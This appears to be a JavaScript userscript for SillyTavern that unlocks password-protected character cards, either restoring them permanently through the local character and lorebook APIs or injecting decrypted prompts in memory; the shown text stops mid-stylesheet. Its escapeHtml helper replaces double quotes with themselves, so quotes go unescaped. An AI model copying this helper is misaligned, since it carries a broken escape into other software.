/**
 * TavernHelper Character Unlocker Runtime (v3 - Dual Edition)
 * Supports two author-selectable protection modes stored in `encrypted_vault.mode`:
 *   1. `full_restore` (验密完全还原版):
 *      Verifies password once, then permanently writes decrypted character fields, greetings,
 *      and standalone World Info (Lorebook) back into local SillyTavern / TauriTavern, removing
 *      the lock & unlocker script so the card behaves 100% identically to a normal native card.
 *   2. `memory_play` (防导出纯玩简介版):
 *      Displays author's custom public intro (`vault.intro`), keeps card fields & lorebook empty
 *      on disk to prevent plaintext re-export, replaces Floor 0 greeting on unlock, and dynamically
 *      injects decrypted prompts + lorebook in memory on each generation turn.
 */
(async function () {
  'use strict';

  /*__VAULT_CORE_INJECT__*/

  const Core = globalThis.CardVaultCore || window.CardVaultCore;
  if (!Core) {
    console.error('[CardVault] Fatal: CardVaultCore failed to initialize!');
    return;
  }

  const topWin = window.parent || window;
  const topDoc = topWin.document;

  const BTN_UNLOCK = '🔑 解锁角色卡';
  const BTN_LOCKED_STATUS = '📖 角色简介 / 密钥管理';
  const MODAL_ID = 'th-card-vault-modal-overlay';
  const INLINE_BAR_ID = 'th-card-vault-inline-bar';
  const PROMPT_PREFIX = 'card_vault_inj_';

  let unlockedCardId = null;
  let unlockedPayload = null;
  let activePromptIds = [];
  const memoryKeys = new Map();
  const vaultSaves = new Map();
  let lorebookPanel = null;

  function escapeHtml(str) {
    return String(str || '')
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '"')
      .replace(/'/g, '&#39;');
  }

  function getSTContext() {
    try {
      if (topWin.SillyTavern && typeof topWin.SillyTavern.getContext === 'function') {
        return topWin.SillyTavern.getContext();
      }
      if (window.SillyTavern && typeof window.SillyTavern.getContext === 'function') {
        return window.SillyTavern.getContext();
      }
    } catch (_) {}
    return null;
  }

  function notify(type, msg, title) {
    const t = topWin.toastr || (typeof toastr !== 'undefined' ? toastr : null);
    if (t && typeof t[type] === 'function') {
      t[type](msg, title || '🔒 角色卡加密保护');
    }
  }

  async function getCurrentVaultInfoAsync() {
    try {
      const ctx = getSTContext();
      if (ctx && ctx.characterId !== undefined && ctx.characters && ctx.characters[ctx.characterId]) {
        if (ctx.characters[ctx.characterId].shallow && typeof ctx.unshallowCharacter === 'function') {
          await ctx.unshallowCharacter(String(ctx.characterId));
        }
        const ch = ctx.characters[ctx.characterId];
        let ext = (ch.data && ch.data.extensions) || ch.extensions || {};
        if (!ext[Core.VAULT_EXT_KEY] && typeof ch.json_data === 'string' && ch.json_data.length > 0) {
          try {
            const rawJson = JSON.parse(ch.json_data);
            ext = (rawJson.data && rawJson.data.extensions) || rawJson.extensions || ext;
          } catch (_) {}
        }
        const vault = ext[Core.VAULT_EXT_KEY];
        if (vault && vault.v === 1) {
          return {
            chid: ctx.characterId,
            charData: ch,
            charName: (ch.data && ch.data.name) || ch.name || '角色',
            avatar: ch.avatar || '',
            vault
          };
        }
      }

      if (typeof getCharData === 'function') {
        const ch2 = getCharData('current');
        if (ch2) {
          const ext2 = (ch2.data && ch2.data.extensions) || ch2.extensions || {};
          const vault2 = ext2[Core.VAULT_EXT_KEY];
          if (vault2 && vault2.v === 1) {
            return {
              chid: ctx ? ctx.characterId : undefined,
              charData: ch2,
              charName: (ch2.data && ch2.data.name) || ch2.name || '角色',
              avatar: ch2.avatar || '',
              vault: vault2
            };
          }
        }
      }
    } catch (e) {
      console.warn('[CardVault] getCurrentVaultInfoAsync error:', e);
    }
    return null;
  }

  function getCurrentVaultInfoSync() {
    try {
      const ctx = getSTContext();
      if (ctx && ctx.characterId !== undefined && ctx.characters && ctx.characters[ctx.characterId]) {
        const ch = ctx.characters[ctx.characterId];
        let ext = (ch.data && ch.data.extensions) || ch.extensions || {};
        if (!ext[Core.VAULT_EXT_KEY] && typeof ch.json_data === 'string' && ch.json_data.length > 0) {
          try {
            const rawJson = JSON.parse(ch.json_data);
            ext = (rawJson.data && rawJson.data.extensions) || rawJson.extensions || ext;
          } catch (_) {}
        }
        const vault = ext[Core.VAULT_EXT_KEY];
        if (vault && vault.v === 1) {
          return {
            chid: ctx.characterId,
            charData: ch,
            charName: (ch.data && ch.data.name) || ch.name || '角色',
            avatar: ch.avatar || '',
            vault
          };
        }
      }
      if (typeof getCharData === 'function') {
        const ch2 = getCharData('current');
        const ext2 = (ch2 && ((ch2.data && ch2.data.extensions) || ch2.extensions)) || {};
        const vault2 = ext2[Core.VAULT_EXT_KEY];
        if (vault2 && vault2.v === 1) {
          return {
            chid: ctx ? ctx.characterId : undefined,
            charData: ch2,
            charName: (ch2.data && ch2.data.name) || ch2.name || '角色',
            avatar: ch2.avatar || '',
            vault: vault2
          };
        }
      }
    } catch (_) {}
    return null;
  }

  function getStorageKey(cardId) {
    return 'th_card_vault_dk_v1:' + cardId;
  }

  function tryAutoUnlockFromCache(vault) {
    if (unlockedCardId === vault.card_id && unlockedPayload) {
      return unlockedPayload;
    }
    try {
      const cachedKeyB64 = topWin.localStorage.getItem(getStorageKey(vault.card_id));
      if (!cachedKeyB64) return null;
      const keyBytes = Core.base64ToBytes(cachedKeyB64);
      if (keyBytes.length !== 32) return null;
      const payload = Core.decryptVaultWithKey(vault, keyBytes);
      if (!payload) {
        topWin.localStorage.removeItem(getStorageKey(vault.card_id));
        return null;
      }
      unlockedCardId = vault.card_id;
      unlockedPayload = payload;
      memoryKeys.set(vault.card_id, keyBytes);
      return payload;
    } catch (_) {
      return null;
    }
  }

  function clearInjectedPrompts() {
    if (activePromptIds.length > 0 && typeof uninjectPrompts === 'function') {
      try {
        uninjectPrompts(activePromptIds);
      } catch (_) {}
      activePromptIds = [];
    }
  }

  // ============================================================================
  // MODE A (`full_restore`): Permanent Native Card & Worldbook Restoration!
  // ============================================================================
  function convertCharacterBookToSTWorldInfo(characterBook) {
    const rawEntries = Array.isArray(characterBook.entries)
      ? characterBook.entries
      : Object.values(characterBook.entries || {});
    const entriesObj = {};

    rawEntries.forEach((entry, index) => {
      if (!entry) return;
      const uid = entry.id !== undefined && entry.id !== null ? entry.id : index;
      const ext = entry.extensions || {};
      const posNum =
        typeof ext.position === 'number'
          ? ext.position
          : entry.position === 'before_char'
          ? 0
          : 1;

      entriesObj[uid] = {
        uid,
        key: Array.isArray(entry.keys) ? entry.keys : Array.isArray(entry.key) ? entry.key : [],
        keysecondary: Array.isArray(entry.secondary_keys)
          ? entry.secondary_keys
          : Array.isArray(entry.keysecondary)
          ? entry.keysecondary
          : [],
        comment: entry.comment || '',
        content: entry.content || '',
        constant: Boolean(entry.constant),
        vectorized: Boolean(ext.vectorized ?? entry.vectorized ?? false),
        selective: entry.selective !== undefined ? Boolean(entry.selective) : true,
        selectiveLogic: ext.selectiveLogic ?? entry.selectiveLogic ?? 0,
        addMemo: Boolean(entry.comment),
        order: entry.insertion_order ?? entry.order ?? 100,
        position: posNum,
        disable: entry.enabled !== undefined ? !entry.enabled : Boolean(entry.disable),
        excludeRecursion: Boolean(ext.exclude_recursion ?? entry.excludeRecursion ?? false),
        preventRecursion: Boolean(ext.prevent_recursion ?? entry.preventRecursion ?? false),
        delayUntilRecursion: ext.delay_until_recursion ?? entry.delayUntilRecursion ?? false,
        probability: ext.probability ?? entry.probability ?? 100,
        useProbability: ext.useProbability ?? entry.useProbability ?? true,
        depth: ext.depth ?? entry.depth ?? 4,
        group: ext.group ?? entry.group ?? '',
        groupOverride: Boolean(ext.group_override ?? entry.groupOverride ?? false),
        groupWeight: ext.group_weight ?? entry.groupWeight ?? 100,
        scanDepth: ext.scan_depth ?? entry.scanDepth ?? null,
        caseSensitive: ext.case_sensitive ?? entry.caseSensitive ?? null,
        matchWholeWords: ext.match_whole_words ?? entry.matchWholeWords ?? null,
        useGroupScoring: ext.use_group_scoring ?? entry.useGroupScoring ?? null,
        automationId: ext.automation_id ?? entry.automationId ?? '',
        role: ext.role ?? entry.role ?? 0,
        sticky: ext.sticky ?? entry.sticky ?? null,
        cooldown: ext.cooldown ?? entry.cooldown ?? null,
        delay: ext.delay ?? entry.delay ?? null,
        displayIndex: ext.display_index ?? index,
        outletName: ext.outlet_name ?? '',
        matchPersonaDescription: Boolean(ext.match_persona_description ?? false),
        matchCharacterDescription: Boolean(ext.match_character_description ?? false),
        matchCharacterPersonality: Boolean(ext.match_character_personality ?? false),
        matchCharacterDepthPrompt: Boolean(ext.match_character_depth_prompt ?? false),
        matchScenario: Boolean(ext.match_scenario ?? false),
        matchCreatorNotes: Boolean(ext.match_creator_notes ?? false),
        triggers: Array.isArray(ext.triggers) ? ext.triggers : [],
        ignoreBudget: Boolean(ext.ignore_budget ?? false),
        extensions: ext
      };
    });

    return {
      entries: entriesObj,
      originalData: characterBook
    };
  }

  function sanitizeWorldFileName(name) {
    return String(name || 'Lorebook')
      .replace(/[<>:"/\\|?*\x00-\x1F]/g, '_')
      .trim() || 'Lorebook';
  }

  async function permanentlyRestoreNativeCard(info, payload) {
    const ctx = getSTContext();
    if (!ctx || typeof ctx.getRequestHeaders !== 'function') {
      throw new Error('无法获取酒馆上下文接口 (SillyTavern.getContext)');
    }

    const ch = info.charData;
    const f = payload.fields || {};
    const g = payload.greetings || {};

    // 1. If the card has an embedded character_book, write it directly to `/api/worldinfo/edit` so it becomes an editable native Worldbook!
    let boundWorldName = '';
    const hasBook =
      payload.character_book &&
      payload.character_book.entries &&
      (Array.isArray(payload.character_book.entries)
        ? payload.character_book.entries.length > 0
        : Object.keys(payload.character_book.entries).length > 0);

    if (hasBook) {
      const rawBookName =
        payload.character_book.name ||
        `${info.avatar ? info.avatar.replace(/\.png$/i, '') : info.charName}_世界书`;
      boundWorldName = sanitizeWorldFileName(rawBookName);
      const stWorldData = convertCharacterBookToSTWorldInfo(payload.character_book);

      const wiResp = await topWin.fetch('/api/worldinfo/edit', {
        method: 'POST',
        headers: ctx.getRequestHeaders(),
        body: JSON.stringify({
          name: boundWorldName,
          data: stWorldData
        })
      });
      if (!wiResp.ok) {
        throw new Error('写入世界书文件失败 (HTTP ' + wiResp.status + ')');
      }
    }

    // 2. Clean extensions: remove `encrypted_vault` and remove our unlocker script from `tavern_helper.scripts` & `TavernHelper_scripts`
    const cleanExt = JSON.parse(JSON.stringify((ch.data && ch.data.extensions) || ch.extensions || {}));
    delete cleanExt[Core.VAULT_EXT_KEY];
    delete cleanExt.TavernHelper_scripts;
    if (f.depth_prompt) {
      cleanExt.depth_prompt = f.depth_prompt;
    } else {
      cleanExt.depth_prompt = { prompt: '', depth: 4, role: 'system' };
    }
    if (boundWorldName) {
      cleanExt.world = boundWorldName;
    }
    if (cleanExt.tavern_helper && Array.isArray(cleanExt.tavern_helper.scripts)) {
      cleanExt.tavern_helper.scripts = cleanExt.tavern_helper.scripts.filter(
        s => !(s && typeof s.id === 'string' && s.id.startsWith('card_vault_unlocker_'))
      );
    }

    // Build clean base V2 json_data for `/api/characters/edit`
    const baseJson = ch.json_data ? JSON.parse(ch.json_data) : JSON.parse(JSON.stringify(ch));
    delete baseJson.json_data;
    if (!baseJson.data) baseJson.data = {};
    baseJson.data.extensions = cleanExt;
    if (hasBook) {
      baseJson.data.character_book = payload.character_book;
    }

    const formData = new FormData();
    formData.append('ch_name', info.charName);
    formData.append('avatar_url', info.avatar);
    formData.append('description', f.description || '');
    formData.append('personality', f.personality || '');
    formData.append('scenario', f.scenario || '');
    formData.append('first_mes', g.first_mes || '');
    formData.append('mes_example', f.mes_example || '');
    formData.append(
      'creator_notes',
      f.creator_notes !== undefined ? f.creator_notes : (ch.data && ch.data.creator_notes) || ''
    );
    formData.append('system_prompt', f.system_prompt || '');
    formData.append('post_history_instructions', f.post_history_instructions || '');
    formData.append('creator', (ch.data && ch.data.creator) || '');
    formData.append('character_version', (ch.data && ch.data.character_version) || '');
    formData.append('talkativeness', String(cleanExt.talkativeness ?? 0.5));
    formData.append('fav', String(Boolean(cleanExt.fav)));
    formData.append('tags', Array.isArray(ch.data && ch.data.tags) ? ch.data.tags.join(',') : '');
    formData.append('world', boundWorldName || '');
    formData.append('depth_prompt_prompt', (f.depth_prompt && f.depth_prompt.prompt) || '');
    formData.append('depth_prompt_depth', String((f.depth_prompt && f.depth_prompt.depth) ?? 4));
    formData.append('depth_prompt_role', (f.depth_prompt && f.depth_prompt.role) || 'system');
    formData.append('chat', ch.chat || '');
    formData.append('create_date', ch.create_date || new Date().toISOString());

    const altList = Array.isArray(g.alternate_greetings) ? g.alternate_greetings : [];
    for (const alt of altList) {
      formData.append('alternate_greetings', alt);
    }

    formData.append('json_data', JSON.stringify(baseJson));
    formData.append('extensions', JSON.stringify(cleanExt));

    const editHeaders = Object.assign({}, ctx.getRequestHeaders());
    delete editHeaders['Content-Type'];

    const charResp = await topWin.fetch('/api/characters/edit', {
      method: 'POST',
      headers: editHeaders,
      body: formData,
      cache: 'no-cache'
    });
    if (!charResp.ok) {
      throw new Error('写回角色卡文件失败 (HTTP ' + charResp.status + ')');
    }

    // 3. Replace Floor 0 placeholder with real greetings in the current chat!
    await syncFirstMessageIfLocked(payload, true);

    // 4. Refresh UI, World Info dropdowns, Character editor & TavernHelper script store
    try {
      const bar = topDoc.getElementById(INLINE_BAR_ID);
      if (bar) bar.remove();
      if (typeof replaceScriptButtons === 'function') replaceScriptButtons([]);
    } catch (_) {}

    notify(
      'success',
      `「${info.charName}」已完成永久解密还原！正在刷新界面以加载完整人设与世界书…`,
      '🎉 角色卡已还原为原生卡'
    );

    // Reloading page after 600ms guarantees World Info dropdowns, Character Right Panel, and TavernHelper stores are 100% synced cleanly on both ST & TauriTavern!
    setTimeout(() => {
      try {
        topWin.location.reload();
      } catch (_) {}
    }, 650);
  }

  // ============================================================================
  // MODE B (`memory_play`): Dynamic In-Memory Prompt & Lorebook Injection
  // ============================================================================
  function replaceMacros(text, charName) {
    if (!text) return '';
    let userName = 'User';
    try {
      const ctx = getSTContext();
      if (ctx && ctx.name1) userName = ctx.name1;
    } catch (_) {}
    return String(text)
      .replace(/\{\{char\}\}/gi, charName)
      .replace(/\{\{user\}\}/gi, userName);
  }

  function matchKey(haystack, haystackLower, rawKey, caseSensitive) {
    if (!rawKey) return false;
    const key = String(rawKey).trim();
    if (!key) return false;
    if (key.startsWith('/') && key.lastIndexOf('/') > 0) {
      const lastSlash = key.lastIndexOf('/');
      try {
        return new RegExp(key.slice(1, lastSlash), key.slice(lastSlash + 1)).test(haystack);
      } catch (_) {
        return false;
      }
    }
    return caseSensitive ? haystack.includes(key) : haystackLower.includes(key.toLowerCase());
  }

  function evaluateLorebookEntries(book, scanText, charName) {
    if (!book || !book.entries) return [];
    const rawList = Array.isArray(book.entries) ? book.entries : Object.values(book.entries);
    const haystack = String(scanText || '');
    const haystackLower = haystack.toLowerCase();
    const matched = [];

    for (let i = 0; i < rawList.length; i++) {
      const entry = rawList[i];
      if (!entry) continue;
      if (entry.enabled === false || entry.disable === true) continue;
      if (!entry.content || !String(entry.content).trim()) continue;

      const ext = entry.extensions || {};
      const prob = Number(ext.probability ?? entry.probability ?? 100);
      if (!Number.isFinite(prob) || prob <= 0 || (prob < 100 && Math.random() * 100 >= prob)) continue;

      let triggered = Boolean(entry.constant);
      if (!triggered) {
        const keys = Array.isArray(entry.keys) ? entry.keys : Array.isArray(entry.key) ? entry.key : [];
        const caseSensitive = Boolean(ext.case_sensitive ?? entry.case_sensitive ?? entry.caseSensitive ?? false);
        if (keys.length === 0) continue;
        if (!keys.some(k => matchKey(haystack, haystackLower, k, caseSensitive))) continue;

        const secondaryKeys = Array.isArray(entry.secondary_keys)
          ? entry.secondary_keys
          : Array.isArray(entry.keysecondary)
          ? entry.keysecondary
          : [];

        if (entry.selective !== false && secondaryKeys.length > 0) {
          const logic = Number(ext.selectiveLogic ?? entry.selectiveLogic ?? 0);
          const hits = secondaryKeys.filter(k => matchKey(haystack, haystackLower, k, caseSensitive)).length;
          if (logic === 0) triggered = hits > 0;
          else if (logic === 1) triggered = hits < secondaryKeys.length;
          else if (logic === 2) triggered = hits === 0;
          else if (logic === 3) triggered = hits === secondaryKeys.length;
          else triggered = hits > 0;
        } else {
          triggered = true;
        }
      }

      if (triggered) {
        const roleNum = ext.role ?? entry.role ?? 0;
        const role = roleNum === 1 || roleNum === '1' || roleNum === 'user' ? 'user' :
          roleNum === 2 || roleNum === '2' || roleNum === 'assistant' ? 'assistant' : 'system';
        let depth = 9998;
        const pos = ext.position ?? entry.position;
        const position = pos === 4 || pos === '4' || pos === 'at_depth' ? 'at_depth' :
          pos === 0 || pos === '0' || pos === 'before_char' ? 'before_char' : 'after_char';
        if (position === 'at_depth') {
          const value = Number(ext.depth ?? entry.depth ?? 4);
          depth = Number.isFinite(value) ? Math.max(0, Math.floor(value)) : 4;
        }
        matched.push({
          order: Number(entry.insertion_order ?? entry.order ?? i),
          position,
          depth,
          role,
          content: replaceMacros(entry.content, charName)
        });
      }
    }

    matched.sort((a, b) => a.order - b.order);
    return matched;
  }

  function applyDecryptedPromptsForTurn(info, payload) {
    if (unlockedCardId === info.vault.card_id && unlockedPayload) payload = unlockedPayload;
    clearInjectedPrompts();
    if (typeof injectPrompts !== 'function') return;

    const f = payload.fields || {};
    const charName = info.charName;
    const promptsToInject = [];

    const coreParts = [];
    if (f.system_prompt && f.system_prompt.trim()) coreParts.push(replaceMacros(f.system_prompt, charName));
    if (f.description && f.description.trim()) coreParts.push(`[${charName}'s Description]\n` + replaceMacros(f.description, charName));
    if (f.personality && f.personality.trim()) coreParts.push(`[${charName}'s Personality]\n` + replaceMacros(f.personality, charName));
    if (f.scenario && f.scenario.trim()) coreParts.push(`[Scenario]\n` + replaceMacros(f.scenario, charName));
    if (f.mes_example && f.mes_example.trim()) coreParts.push(`[Dialogue Examples]\n` + replaceMacros(f.mes_example, charName));

    let recentChatText = '';
    try {
      const ctx = getSTContext();
      if (ctx && Array.isArray(ctx.chat)) {
        recentChatText = ctx.chat.slice(-12).map(m => m.mes || '').join('\n');
      } else if (typeof getChatMessages === 'function') {
        recentChatText = (getChatMessages('-12--1') || []).map(m => m.message || '').join('\n');
      }
    } catch (_) {}

    const loreEntries = evaluateLorebookEntries(
      payload.character_book,
      recentChatText + '\n' + coreParts.join('\n'),
      charName
    );
    const beforeLore = loreEntries.filter(e => e.position === 'before_char');
    const afterLore = loreEntries.filter(e => e.position === 'after_char');
    const customDepthLore = loreEntries.filter(e => e.position === 'at_depth');
    const highDepthParts = [
      ...beforeLore.map(entry => ({ role: entry.role, content: entry.content })),
      ...(coreParts.length ? [{ role: 'system', content: coreParts.join('\n\n') }] : []),
      ...afterLore.map(entry => ({ role: entry.role, content: entry.content }))
    ];
    const groups = [];
    for (const part of highDepthParts) {
      const last = groups[groups.length - 1];
      if (last && last.role === part.role) last.content += '\n\n' + part.content;
      else groups.push({ ...part });
    }
    groups.forEach((group, index) => promptsToInject.push({
      id: PROMPT_PREFIX + 'core_defs_' + index,
      position: 'in_chat',
      depth: 9999,
      role: group.role,
      content: group.content,
      should_scan: true
    }));

    customDepthLore.forEach((entry, idx) => {
      promptsToInject.push({
        id: PROMPT_PREFIX + 'lore_' + idx,
        position: 'in_chat',
        depth: entry.depth,
        role: entry.role,
        content: entry.content,
        should_scan: false
      });
    });

    if (f.depth_prompt && f.depth_prompt.prompt && String(f.depth_prompt.prompt).trim()) {
      const dpRole = f.depth_prompt.role === 'user' || f.depth_prompt.role === 'assistant' ? f.depth_prompt.role : 'system';
      promptsToInject.push({
        id: PROMPT_PREFIX + 'depth_note',
        position: 'in_chat',
        depth: typeof f.depth_prompt.depth === 'number' ? f.depth_prompt.depth : 4,
        role: dpRole,
        content: replaceMacros(f.depth_prompt.prompt, charName),
        should_scan: false
      });
    }

    if (f.post_history_instructions && f.post_history_instructions.trim()) {
      promptsToInject.push({
        id: PROMPT_PREFIX + 'phi_d0',
        position: 'in_chat',
        depth: 0,
        role: 'system',
        content: replaceMacros(f.post_history_instructions, charName),
        should_scan: false
      });
    }

    if (promptsToInject.length > 0) {
      activePromptIds = promptsToInject.map(p => p.id);
      injectPrompts(promptsToInject, { once: true });
    }
  }

  // ============================================================================
  // Floor 0 Greeting Replacement
  // ============================================================================
  function isPlaceholderText(txt) {
    const s = String(txt || '').trim();
    return (
      s === '' ||
      s.includes('【角色卡已加密保护】') ||
      s.includes('本角色卡受密码保护') ||
      s.includes('cv-f0-pwd') ||
      s.startsWith('> 🔒')
    );
  }

  async function syncFirstMessageIfLocked(payload, forceOverwrite) {
    try {
      const g = (payload && payload.greetings) || {};
      const primaryGreeting = typeof g.first_mes === 'string' ? g.first_mes : '';
      const altGreetings = Array.isArray(g.alternate_greetings)
        ? g.alternate_greetings.filter(x => typeof x === 'string' && x.length > 0)
        : [];
      const allGreetings = primaryGreeting ? [primaryGreeting, ...altGreetings] : altGreetings;

      if (allGreetings.length === 0 || !allGreetings[0].trim()) {
        return 'empty_in_vault';
      }

      const ctx = getSTContext();
      const rawChat0 = ctx && Array.isArray(ctx.chat) ? ctx.chat[0] : null;
      if (!rawChat0) return 'no_chat0';
      if (rawChat0.is_user) return 'chat0_is_user';

      if (!forceOverwrite && !isPlaceholderText(rawChat0.mes)) {
        return 'already_real';
      }

      rawChat0.mes = allGreetings[0];
      rawChat0.swipe_id = 0;
      rawChat0.swipes = allGreetings.slice();
      rawChat0.swipe_info = allGreetings.map(() => ({
        send_date: rawChat0.send_date || new Date().toISOString(),
        extra: {}
      }));

      if (typeof setChatMessages === 'function') {
        if (allGreetings.length === 1) {
          await setChatMessages([{ message_id: 0, message: allGreetings[0] }], { refresh: 'all' });
        } else {
          await setChatMessages([{ message_id: 0, swipe_id: 0, swipes: allGreetings }], { refresh: 'all' });
        }
      } else if (typeof setChatMessage === 'function') {
        await setChatMessage({ message: allGreetings[0] }, 0, { refresh: 'all' });
      } else if (ctx && typeof ctx.saveChatConditional === 'function') {
        await ctx.saveChatConditional();
        if (typeof ctx.reloadCurrentChat === 'function') {
          await ctx.reloadCurrentChat();
        }
      }
      return 'replaced';
    } catch (e) {
      console.error('[CardVault] syncFirstMessageIfLocked error:', e);
      return 'error';
    }
  }

  // ============================================================================
  // UI Controls & Author Intro Display
  // ============================================================================
  function cloneJson(value) { return JSON.parse(JSON.stringify(value)); }

  function setLorebookSaveStatus(cardId, status) {
    if (lorebookPanel && lorebookPanel.info.vault.card_id === cardId) lorebookPanel.status.textContent = status;
  }

  function saveReencryptedVaultToCard(info, updatedPayload) {
    const cardId = info.vault.card_id;
    if ((info.vault.mode || 'memory_play') !== 'memory_play') return Promise.reject(new Error('仅纯玩模式可保存加密世界书'));
    let state = vaultSaves.get(cardId);
    if (!state) { state = { pending: null, running: null, error: null }; vaultSaves.set(cardId, state); }
    state.pending = { payload: cloneJson(updatedPayload), source: updatedPayload, base: unlockedPayload, info };
    if (state.running) return state.running;
    state.running = (async () => {
      while (state.pending) {
        const job = state.pending;
        state.pending = null;
        setLorebookSaveStatus(cardId, '加密保存中...');
        try {
          const ctx = getSTContext();
          if (!ctx || typeof ctx.getRequestHeaders !== 'function') throw new Error('未读取到酒馆请求接口');
          const ch = (ctx.characters && ctx.characters[job.info.chid]) || job.info.charData;
          if (!ch || (job.info.avatar && ch.avatar !== job.info.avatar)) throw new Error('角色已移除或位置已变化，保存已停止');
          const baseJson = ch.json_data ? JSON.parse(ch.json_data) : cloneJson(ch.data ?
            { spec: 'chara_card_v2', spec_version: '2.0', data: ch.data } : ch);
          const data = ch.data || baseJson.data || ch;
          const currentVault = data.extensions && data.extensions[Core.VAULT_EXT_KEY] || job.info.vault;
          if (currentVault.card_id !== cardId) throw new Error('角色保险箱标识已变化');
          let keyBytes = memoryKeys.get(cardId);
          if (!keyBytes) {
            const stored = topWin.localStorage.getItem(getStorageKey(cardId));
            if (!stored || !/^[A-Za-z0-9+/]{43}=$/.test(stored)) throw new Error('缺少有效的本机解密密钥');
            keyBytes = Core.base64ToBytes(stored);
          }
          if (!keyBytes || keyBytes.length !== 32) throw new Error('本机解密密钥长度无效');
          const newVault = Core.reencryptVaultWithKey(currentVault, job.payload, keyBytes);
          const extensions = { ...cloneJson(data.extensions || {}), [Core.VAULT_EXT_KEY]: newVault };
          if (!baseJson.data) baseJson.data = cloneJson(data);
          baseJson.data.extensions = { ...baseJson.data.extensions, [Core.VAULT_EXT_KEY]: newVault };
          if (baseJson.extensions && baseJson.extensions[Core.VAULT_EXT_KEY]) baseJson.extensions[Core.VAULT_EXT_KEY] = newVault;
          const form = new FormData();
          form.append('ch_name', data.name ?? ch.name ?? job.info.charName);
          form.append('avatar_url', ch.avatar || job.info.avatar);
          for (const field of ['description', 'personality', 'scenario', 'first_mes', 'mes_example',
            'creator_notes', 'system_prompt', 'post_history_instructions', 'creator', 'character_version']) form.append(field, data[field] ?? ch[field] ?? '');
          for (const field of ['chat', 'create_date']) form.append(field, ch[field] ?? data[field] ?? '');
          form.append('tags', Array.isArray(data.tags) ? data.tags.join(',') : data.tags ?? '');
          form.append('talkativeness', String(extensions.talkativeness ?? ch.talkativeness ?? 0.5));
          form.append('fav', String(extensions.fav ?? ch.fav ?? false));
          form.append('world', extensions.world ?? '');
          form.append('depth_prompt_prompt', extensions.depth_prompt?.prompt ?? '');
          form.append('depth_prompt_depth', String(extensions.depth_prompt?.depth ?? 4));
          form.append('depth_prompt_role', extensions.depth_prompt?.role ?? 'system');
          for (const greeting of data.alternate_greetings || []) form.append('alternate_greetings', greeting);
          form.append('extensions', JSON.stringify(extensions));
          form.append('json_data', JSON.stringify(baseJson));
          const headers = { ...ctx.getRequestHeaders() };
          for (const key of Object.keys(headers)) if (key.toLowerCase() === 'content-type') delete headers[key];
          const response = await topWin.fetch('/api/characters/edit', { method: 'POST', headers, body: form, cache: 'no-cache', keepalive: true });
          if (!response.ok) throw new Error('写回加密角色卡失败 (HTTP ' + response.status + ')');
          if (ch.data) ch.data.extensions = extensions;
          if (ch.extensions) ch.extensions = { ...ch.extensions, [Core.VAULT_EXT_KEY]: newVault };
          ch.json_data = JSON.stringify(baseJson);
          job.info.vault = newVault; job.info.charData = ch; info.vault = newVault;
          if (unlockedCardId === cardId && unlockedPayload === job.base) unlockedPayload = job.source;
          state.error = null;
          const hasEdits = lorebookPanel && lorebookPanel.info.vault.card_id === cardId && lorebookPanel.timer;
          setLorebookSaveStatus(cardId, state.pending || hasEdits ? '加密保存中...' : '已加密保存 ✓');
        } catch (error) {
          if (!state.pending) state.pending = job;
          state.error = error; setLorebookSaveStatus(cardId, '保存失败，点此重试'); throw error;
        }
      }
    })().finally(() => { state.running = null; });
    return state.running;
  }

  function loreElement(tag, className, text) {
    const el = topDoc.createElement(tag);
    if (className) el.className = className;
    if (text !== undefined) el.textContent = text;
    return el;
  }

  function loreButton(parent, text, action) {
    const button = loreElement('button', 'menu_button', text);
    button.type = 'button'; button.onclick = action; parent.appendChild(button); return button;
  }

  function lorePosition(entry) {
    const pos = entry.extensions?.position ?? entry.position;
    return [4, '4', 'at_depth'].includes(pos) ? 'at_depth' : [0, '0', 'before_char'].includes(pos) ? 'before_char' : 'after_char';
  }

  function updateLorebookButton(info) {
    const button = topDoc.getElementById('th-card-vault-lorebook-button');
    if (!button || unlockedCardId !== info.vault.card_id || !unlockedPayload) return;
    const book = unlockedPayload.character_book;
    const policy = Core.normalizeLorebookPolicy(unlockedPayload.lorebook_policy, book);
    const visible = Core.getLorebookEntriesArray(book).filter((entry, index) => Core.getEntryPermission(entry, index, policy) !== 'hidden');
    button.textContent = '世界书 (' + visible.filter(e => e.enabled !== false && e.disable !== true).length + '/' + visible.length + ')';
  }

  async function flushLorebookPanel(panel = lorebookPanel) {
    if (!panel) return;
    if (panel.timer) { clearTimeout(panel.timer); panel.timer = null; }
    const state = vaultSaves.get(panel.info.vault.card_id);
    if (panel.dirty || state?.error) {
      const payload = panel.payload; panel.dirty = false;
      try { await saveReencryptedVaultToCard(panel.info, payload); }
      catch (error) { panel.dirty = true; throw error; }
    } else if (state?.running) await state.running;
  }

  function removeLorebookPanel(panel) {
    if (panel.timer) clearTimeout(panel.timer);
    panel.root.remove(); topDoc.getElementById('th-card-vault-lorebook-style')?.remove();
    if (lorebookPanel === panel) lorebookPanel = null;
  }

  function closeLorebookPanel(force = false) {
    const panel = lorebookPanel;
    if (!panel) return Promise.resolve();
    const saving = flushLorebookPanel(panel);
    if (force) removeLorebookPanel(panel);
    return saving.then(() => { if (!force) removeLorebookPanel(panel); });
  }

  function reportLorebookError(error) {
    console.error('[CardVault] Lorebook save:', error); notify('error', error.message);
  }

  function splitLorebookKeys(text) {
    const source = String(text ?? '');
    const keys = [];
    let current = '';
    let inRegex = false;
    let escaped = false;
    for (const char of source) {
      if (inRegex) {
        current += char;
        if (escaped) escaped = false;
        else if (char.charCodeAt(0) === 92) escaped = true;
        else if (char === '/') inRegex = false;
        continue;
      }
      if (char === '/' && current.trim() === '') inRegex = true;
      if ((char === ',' || char === '，') && !inRegex) {
        const value = current.trim();
        if (value) keys.push(value);
        current = '';
      } else {
        current += char;
      }
    }
    const value = current.trim();
    if (value) keys.push(value);
    return keys;
  }

  function openLorebookPanel(info) {
    if (info.vault.mode === 'full_restore' || unlockedCardId !== info.vault.card_id || !unlockedPayload || lorebookPanel) return;
    const style = loreElement('style'); style.id = 'th-card-vault-lorebook-style';
    style.textContent = `
      #th-card-vault-lorebook{position:fixed;inset:4vh 4vw;z-index:2147483000;display:flex;flex-direction:column;gap:10px;padding:16px;border-radius:12px;box-shadow:0 12px 60px #0008;box-sizing:border-box;color:var(--SmartThemeBodyColor,#e6edf3);background:var(--SmartThemeBlurTintColor,rgba(20,24,33,.96));border:1px solid var(--SmartThemeBorderColor,rgba(255,255,255,.14));font:14px sans-serif}
      #th-card-vault-lorebook *{box-sizing:border-box}
